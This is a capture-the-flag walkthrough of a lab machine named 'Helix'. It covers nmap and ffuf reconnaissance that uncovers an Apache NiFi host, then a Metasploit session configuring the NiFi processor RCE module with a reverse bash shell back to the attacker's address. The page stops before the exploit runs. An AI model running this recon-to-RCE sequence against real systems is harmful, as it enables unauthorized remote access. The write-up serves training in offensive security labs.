---
description: Medium | Linux
hidden: true
---

# Helix



I start with a simple nmap&#x20;

```applescript
nmap -sVC 10.129.73.162
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-15 03:56 -0400
Nmap scan report for 10.129.73.162
Host is up (0.23s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 60:b3:f7:6c:0b:92:ab:00:ac:e7:12:e1:d1:26:9c:1e (ECDSA)
|_  256 c8:30:e6:cb:c6:cd:fc:0c:39:e5:34:04:20:07:b9:b3 (ED25519)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://helix.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 98.35 seconds
                                                             
```

We get 2 TCP ports open. Port 22 (ssh, OpenSSH 8.9p1) and port 80 http and it redirects us to http://helix.htb. We have to add it to /etc/hosts

```ara
echo "10.129.73.162    helix.htb" | sudo tee -a /etc/hosts > /dev/null
```

And we visit port 80&#x20;

<figure><img src="../.gitbook/assets/image (7).png" alt=""><figcaption></figcaption></figure>

Looking at error 404

<figure><img src="../.gitbook/assets/image (8).png" alt=""><figcaption></figcaption></figure>

`/index.htm` and `index.php`  they don't give anything really

The start a project tab has a web form and we try to send a brief while inspecting the network but notthing id being sent

<figure><img src="../.gitbook/assets/image (9).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (10).png" alt=""><figcaption></figcaption></figure>

We run a virtual host scan using ffuf to find additional hosts

```python
ffuf -u http://helix.htb -H "Host: FUZZ.helix.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt  -ac
```

* `-ac` flag stands for autocalibrate filters false positive before starting the scan

And we get one `/flow`&#x20;

```py
┌──(kali㉿kali)-[~]
└─$ ffuf -u http://helix.htb -H "Host: FUZZ.helix.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt -ac 

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://helix.htb
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt
 :: Header           : Host: FUZZ.helix.htb
 :: Follow redirects : false
 :: Calibration      : true
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________

flow                    [Status: 200, Size: 1068, Words: 110, Lines: 28, Duration: 1212ms]
:: Progress: [19966/19966] :: Job [1/1] :: 170 req/sec :: Duration: [0:01:52] :: Errors: 0 ::
```

We add the `/flow.helix.htb` to /etc/hosts abd visit the page which rediects us to to /nifi page

<figure><img src="../.gitbook/assets/image (11).png" alt=""><figcaption></figcaption></figure>

The site uses h2 database





Now we try to create a reverse shell using msfconsole

```apex
msf > use exploit/multi/http/apache_nifi_processor_rce
[*] Using configured payload cmd/unix/reverse_bash
msf exploit(multi/http/apache_nifi_processor_rce) > set LHOST tun0
LHOST => 10.10.15.136
msf exploit(multi/http/apache_nifi_processor_rce) > set RPORT 80
RPORT => 80
msf exploit(multi/http/apache_nifi_processor_rce) > set VHOST flow.helix.htb
VHOST => flow.helix.htb
msf exploit(multi/http/apache_nifi_processor_rce) > set RHOSTS flow.helix.htb
RHOSTS => flow.helix.htb
msf exploit(multi/http/apache_nifi_processor_rce) > set SSL false
[!] Changing the SSL option's value may require changing RPORT!
SSL => false
msf exploit(multi/http/apache_nifi_processor_rce) > 

```
